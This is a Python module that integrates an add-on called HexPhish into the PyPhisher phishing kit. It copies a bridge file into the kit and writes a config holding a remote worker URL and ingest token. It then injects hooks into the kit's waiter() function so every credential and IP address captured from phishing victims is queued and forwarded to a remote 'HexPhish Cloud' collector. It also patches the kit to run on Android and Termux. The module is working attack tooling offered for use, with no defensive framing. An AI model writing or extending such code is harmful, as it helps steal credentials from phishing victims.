"""HexPhish PyPhisher integration.

Copies the standalone bridge into a PyPhisher checkout, writes ``files/cloud.json``
and injects non-blocking capture hooks into ``waiter()`` so every captured
credential/IP is queued for HexPhish Cloud. Fully reversible and idempotent.

Author: hexvora777
"""
from __future__ import annotations

import json
import os
import re
import shutil
from pathlib import Path

from . import __version__

MARK_BEGIN = "# >>> HEXPHISH BRIDGE >>>"
MARK_END = "# <<< HEXPHISH BRIDGE <<<"
BACKUP_SUFFIX = ".hexphish.bak"

_BRIDGE_DIR = Path(__file__).resolve().parent
_BRIDGE_SOURCE = _BRIDGE_DIR / "bridge.py"

_BOOTSTRAP = f"""{MARK_BEGIN}
def _hexphish_load_bridge():
    try:
        import os as _hx_os, sys as _hx_sys
        _hx_dir = _hx_os.path.dirname(_hx_os.path.abspath(__file__))
        _hx_files = _hx_os.path.join(_hx_dir, "files")
        if _hx_files not in _hx_sys.path:
            _hx_sys.path.insert(0, _hx_files)
        import hexphish_bridge as _hx_bridge
        _hx_bridge.init(_hx_os.path.join(_hx_files, "cloud.json"))
        return _hx_bridge
    except Exception as _hx_exc:
        try:
            print("[hexphish] cloud sync disabled:", _hx_exc)
        except Exception:
            pass
        return None

_hexphish_bridge = _hexphish_load_bridge()
{MARK_END}
"""

_BLOCK_RE = re.compile(
    r"# >>> HEXPHISH BRIDGE >>>.*?# <<< HEXPHISH BRIDGE <<<\n?", re.S
)


class IntegrationError(RuntimeError):
    pass


def _hook_lines(indent: str, method: str, variable: str) -> str:
    return (
        f"{indent}if _hexphish_bridge:\n"
        f"{indent}    try:\n"
        f"{indent}        _hexphish_bridge.{method}({variable})\n"
        f"{indent}    except Exception:\n"
        f"{indent}        pass\n"
    )


def _insert_hook(text: str, assignment_line: str, method: str, variable: str) -> tuple[str, bool]:
    marker = f"_hexphish_bridge.{method}({variable})"
    if marker in text:
        return text, False
    pattern = re.compile(r"^(\s*)" + re.escape(assignment_line) + r"\s*$")
    lines = text.splitlines(keepends=True)
    for index, line in enumerate(lines):
        match = pattern.match(line.rstrip("\r\n"))
        if match:
            indent = match.group(1)
            lines.insert(index + 1, _hook_lines(indent, method, variable))
            return "".join(lines), True
    return text, False


def _patch_android_platform(text: str) -> tuple[str, bool]:
    """Make PyPhisher's OS check accept Android/Termux.

    Python in Termux (and Android app terminals such as AntiGem) reports
    ``platform.uname().system == "Android"`` instead of ``"Linux"``, so upstream
    PyPhisher exits with "Device not supported!" before starting its server.
    Android is Linux underneath, so normalise the platform name for the check.
    """
    if "HexPhish: Android" in text:
        return text, False
    pattern = re.compile(r"^([ \t]*)platform\s*=\s*osinfo\.system\.lower\(\)[ \t]*$", re.M)
    match = pattern.search(text)
    if not match:
        return text, False
    indent = match.group(1)
    replacement = (
        f"{indent}platform = osinfo.system.lower()\n"
        f"{indent}if \"android\" in platform:\n"
        f"{indent}    platform = \"linux\"  # HexPhish: Android reports 'Android' from uname()\n"
    )
    return text[:match.start()] + replacement + text[match.end():], True


def _patch_termux_detection(text: str) -> tuple[str, bool]:
    """Detect Termux-style Android terminals (not only /data/data/com.termux).

    PyPhisher only enables its ``termux-chroot`` wrapper for cloudflared/loclx
    when ``/data/data/com.termux/files/home`` exists. Android app terminals such
    as AntiGem keep the same layout under a different package name; without
    termux-chroot, cloudflared cannot resolve DNS (no /etc/resolv.conf).
    """
    if "HexPhish: Termux-like Android" in text:
        return text, False
    pattern = re.compile(r'^([ \t]*)if[ \t]+isdir\("/data/data/com\.termux/files/home"\)[ \t]*:[ \t]*$', re.M)
    match = pattern.search(text)
    if not match:
        return text, False
    indent = match.group(1)
    replacement = (
        f'{indent}_hx_termux_ok = isdir("/data/data/com.termux/files/home")\n'
        f'{indent}if not _hx_termux_ok and "android" in uname().system.lower():\n'
        f'{indent}    _hx_prefix = getenv("PREFIX") or ""\n'
        f'{indent}    _hx_chroots = ([_hx_prefix + "/bin/termux-chroot"] if _hx_prefix else []) + [\n'
        f'{indent}        home + "/../usr/bin/termux-chroot",\n'
        f'{indent}        "/data/data/com.termux/files/usr/bin/termux-chroot",\n'
        f'{indent}    ]\n'
        f'{indent}    for _hx_candidate in _hx_chroots:\n'
        f'{indent}        if isfile(_hx_candidate):\n'
        f'{indent}            _hx_termux_ok = True\n'
        f'{indent}            break\n'
        f'{indent}if _hx_termux_ok:  # HexPhish: Termux-like Android\n'
    )
    return text[:match.start()] + replacement + text[match.end():], True


def patch_text(text: str) -> tuple[str, dict]:
    """Inject the bridge bootstrap + waiter() hooks into PyPhisher source text."""
    info = {
        "bootstrap": False,
        "visit_hook": False,
        "credential_hook": False,
        "android_fix": False,
        "termux_fix": False,
    }

    stripped = _BLOCK_RE.sub("", text, count=1)
    if stripped != text:
        text = stripped

    text, info["android_fix"] = _patch_android_platform(text)
    text, info["termux_fix"] = _patch_termux_detection(text)

    if "# Color snippets" in text:
        text = text.replace("# Color snippets", _BOOTSTRAP + "# Color snippets", 1)
        info["bootstrap"] = True
    else:
        # Fallback: insert right after the leading module docstring / imports block.
        lines = text.splitlines(keepends=True)
        insert_at = 0
        for idx, line in enumerate(lines[:80]):
            if line.startswith(("from ", "import ")):
                insert_at = idx + 1
        if insert_at == 0:
            insert_at = 1 if lines and lines[0].startswith("#!") else 0
        lines.insert(insert_at, "\n" + _BOOTSTRAP + "\n")
        text = "".join(lines)
        info["bootstrap"] = True

    text, info["visit_hook"] = _insert_hook(text, "ipdata = cat(ip_file)", "push_visit", "ipdata")
    text, info["credential_hook"] = _insert_hook(
        text, "userdata = cat(cred_file)", "push_credential", "userdata"
    )
    return text, info


def install_bridge(pyphisher_dir: str | Path) -> Path:
    base = Path(pyphisher_dir).expanduser().resolve()
    files_dir = base / "files"
    files_dir.mkdir(parents=True, exist_ok=True)
    destination = files_dir / "hexphish_bridge.py"
    if not _BRIDGE_SOURCE.is_file():
        raise IntegrationError(f"bridge source not found: {_BRIDGE_SOURCE}")
    shutil.copyfile(_BRIDGE_SOURCE, destination)
    return destination


def write_cloud_config(pyphisher_dir: str | Path, *, worker_url: str, ingest_token: str,
                       campaign: str = "", target: str = "", source: str = "pyphisher",
                       enabled: bool = True, admin_token: str = "",
                       queue_path: str | None = None) -> Path:
    base = Path(pyphisher_dir).expanduser().resolve()
    files_dir = base / "files"
    files_dir.mkdir(parents=True, exist_ok=True)
    cloud_path = files_dir / "cloud.json"
    data = {}
    if cloud_path.is_file():
        try:
            existing = json.loads(cloud_path.read_text(encoding="utf-8"))
            if isinstance(existing, dict):
                data.update(existing)
        except (OSError, json.JSONDecodeError):
            pass
    data.update({
        "worker_url": str(worker_url or "").strip().rstrip("/"),
        "ingest_token": ingest_token or "",
        "admin_token": admin_token or data.get("admin_token", ""),
        "campaign": campaign or "",
        "target": target or "",
        "source": source or "pyphisher",
        "enabled": bool(enabled),
        "queue_path": queue_path or str(files_dir / "hexphish_queue.db"),
        "flush_interval": int(data.get("flush_interval", 15) or 15),
    })
    cloud_path.write_text(json.dumps(data, indent=2) + "\n", encoding="utf-8")
    try:
        os.chmod(cloud_path, 0o600)
    except OSError:
        pass
    return cloud_path


def patch_pyphisher(pyphisher_dir: str | Path) -> dict:
    base = Path(pyphisher_dir).expanduser().resolve()
    target = base / "pyphisher.py"
    if not target.is_file():
        raise IntegrationError(f"pyphisher.py not found in {base}")
    original = target.read_text(encoding="utf-8", errors="replace")
    backup = base / ("pyphisher.py" + BACKUP_SUFFIX)
    if not backup.exists():
        backup.write_text(original, encoding="utf-8")
    patched, info = patch_text(original)
    target.write_text(patched, encoding="utf-8")
    return {**info, "patched": patched != original, "backup": str(backup), "file": str(target)}


def integrate(pyphisher_dir: str | Path, *, worker_url: str, ingest_token: str,
              campaign: str = "", target: str = "", source: str = "pyphisher",
              enabled: bool = True, admin_token: str = "", patch: bool = True) -> dict:
    base = Path(pyphisher_dir).expanduser().resolve()
    if not (base / "pyphisher.py").is_file():
        raise IntegrationError(f"pyphisher.py not found in {base} — clone PyPhisher first")
    bridge_path = install_bridge(base)
    cloud_path = write_cloud_config(
        base,
        worker_url=worker_url,
        ingest_token=ingest_token,
        campaign=campaign,
        target=target,
        source=source,
        enabled=enabled,
        admin_token=admin_token,
    )
    result = {
        "pyphisher_dir": str(base),
        "bridge": str(bridge_path),
        "config": str(cloud_path),
        "patched": False,
    }
    if patch:
        result.update(patch_pyphisher(base))
    return result


def revert(pyphisher_dir: str | Path) -> dict:
    base = Path(pyphisher_dir).expanduser().resolve()
    target = base / "pyphisher.py"
    backup = base / ("pyphisher.py" + BACKUP_SUFFIX)
    restored = False
    if backup.is_file():
        shutil.copyfile(backup, target)
        backup.unlink()
        restored = True
    elif target.is_file():
        text = target.read_text(encoding="utf-8", errors="replace")
        cleaned = _BLOCK_RE.sub("", text, count=1)
        cleaned = re.sub(r"[ \t]*if _hexphish_bridge:.*?except Exception:\n\s*pass\n", "", cleaned, flags=re.S)
        target.write_text(cleaned, encoding="utf-8")
        restored = cleaned != text
    bridge_copy = base / "files" / "hexphish_bridge.py"
    removed_bridge = False
    if bridge_copy.is_file():
        bridge_copy.unlink()
        removed_bridge = True
    return {"restored": restored, "removed_bridge": removed_bridge, "pyphisher_dir": str(base)}
